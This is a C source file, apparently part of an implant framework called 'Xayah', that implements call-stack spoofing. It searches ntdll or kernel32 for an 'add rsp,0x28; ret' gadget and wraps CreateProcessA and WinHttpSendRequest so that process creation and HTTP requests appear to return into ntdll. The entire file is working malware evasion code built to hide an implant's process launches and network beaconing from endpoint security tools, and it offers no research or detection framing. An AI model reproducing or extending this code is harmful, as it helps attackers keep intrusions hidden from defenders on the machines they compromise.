/*
 * Spoof.c: Stack spoof init + wrappers
 *
 * SpoofCall makes the immediate return address of the callee point into
 * ntdll (add rsp,0x28; ret gadget). Wrappers pass a one-arg proxy so
 * CreateProcessA / WinHttpSendRequest run with a spoofed parent frame.
 */

#include <Xayah.h>
#include <Evasion.h>
#include <Memory.h>
#include <Debug.h>

extern ULONG_PTR SpoofCall( PVOID Gadget, PVOID Fn,
                            ULONG_PTR A0, ULONG_PTR A1,
                            ULONG_PTR A2, ULONG_PTR A3 );

static XAYAH PVOID FindGadget28( PVOID Module )
{
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)Module;
    if ( dos->e_magic != IMAGE_DOS_SIGNATURE ) return NULL;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)( (PBYTE)Module + dos->e_lfanew );
    PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION( nt );

    for ( WORD i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++ ) {
        if ( !( sec->Characteristics & IMAGE_SCN_MEM_EXECUTE ) ) continue;
        PBYTE b = (PBYTE)Module + sec->VirtualAddress;
        DWORD n = sec->Misc.VirtualSize ? sec->Misc.VirtualSize : sec->SizeOfRawData;
        for ( DWORD j = 0; j + 5 <= n; j++ ) {
            if ( b[j]==0x48 && b[j+1]==0x83 && b[j+2]==0xC4 &&
                 b[j+3]==0x28 && b[j+4]==0xC3 )
                return &b[j];
        }
    }
    return NULL;
}

XAYAH BOOL SpoofInit( VOID )
{
    NAMESPACE_XAYAH
    Instance->Evasion.SpoofGadget = FindGadget28( Instance->Modules.Ntdll );
    if ( !Instance->Evasion.SpoofGadget )
        Instance->Evasion.SpoofGadget = FindGadget28( Instance->Modules.Kernel32 );
    if ( Instance->Evasion.SpoofGadget )
        XDBG( "SpoofInit OK" );
    else
        XDBG( "SpoofInit: gadget not found" );
    return Instance->Evasion.SpoofGadget != NULL;
}

/* ---- CreateProcessA ---- */
typedef struct _CPA_PACK {
    LPCSTR App; LPSTR Cmd;
    LPSECURITY_ATTRIBUTES Pa; LPSECURITY_ATTRIBUTES Ta;
    BOOL Inherit; DWORD Flags;
    LPVOID Env; LPCSTR Dir;
    LPSTARTUPINFOA Si; LPPROCESS_INFORMATION Pi;
} CPA_PACK;

XAYAH ULONG_PTR CpaProxy( CPA_PACK *P )
{
    NAMESPACE_XAYAH
    return (ULONG_PTR)Instance->Win32.CreateProcessA(
        P->App, P->Cmd, P->Pa, P->Ta, P->Inherit,
        P->Flags, P->Env, P->Dir, P->Si, P->Pi );
}

XAYAH BOOL SpoofCreateProcessA(
    LPCSTR a, LPSTR b, LPSECURITY_ATTRIBUTES c, LPSECURITY_ATTRIBUTES d,
    BOOL e, DWORD f, LPVOID g, LPCSTR h, LPSTARTUPINFOA i, LPPROCESS_INFORMATION j )
{
    NAMESPACE_XAYAH
    CPA_PACK p;
    p.App=a; p.Cmd=b; p.Pa=c; p.Ta=d; p.Inherit=e;
    p.Flags=f; p.Env=g; p.Dir=h; p.Si=i; p.Pi=j;

    if ( !Instance->Evasion.SpoofGadget )
        return Instance->Win32.CreateProcessA( a,b,c,d,e,f,g,h,i,j );

    return (BOOL)SpoofCall( Instance->Evasion.SpoofGadget, (PVOID)SYMBOL( CpaProxy ),
                            (ULONG_PTR)&p, 0, 0, 0 );
}

/* ---- WinHttpSendRequest ---- */
typedef struct _WHS_PACK {
    HINTERNET Req; LPCWSTR Headers; DWORD HdrLen;
    LPVOID Optional; DWORD OptLen; DWORD Total; DWORD_PTR Ctx;
} WHS_PACK;

XAYAH ULONG_PTR WhsProxy( WHS_PACK *P )
{
    NAMESPACE_XAYAH
    return (ULONG_PTR)Instance->Win32.WinHttpSendRequest(
        P->Req, P->Headers, P->HdrLen,
        P->Optional, P->OptLen, P->Total, P->Ctx );
}

XAYAH BOOL SpoofWinHttpSendRequest(
    HINTERNET Req, LPCWSTR Headers, DWORD HdrLen,
    LPVOID Optional, DWORD OptLen, DWORD Total, DWORD_PTR Ctx )
{
    NAMESPACE_XAYAH
    WHS_PACK p;
    p.Req=Req; p.Headers=Headers; p.HdrLen=HdrLen;
    p.Optional=Optional; p.OptLen=OptLen; p.Total=Total; p.Ctx=Ctx;

    if ( !Instance->Evasion.SpoofGadget )
        return Instance->Win32.WinHttpSendRequest(
            Req, Headers, HdrLen, Optional, OptLen, Total, Ctx );

    return (BOOL)SpoofCall( Instance->Evasion.SpoofGadget, (PVOID)SYMBOL( WhsProxy ),
                            (ULONG_PTR)&p, 0, 0, 0 );
}
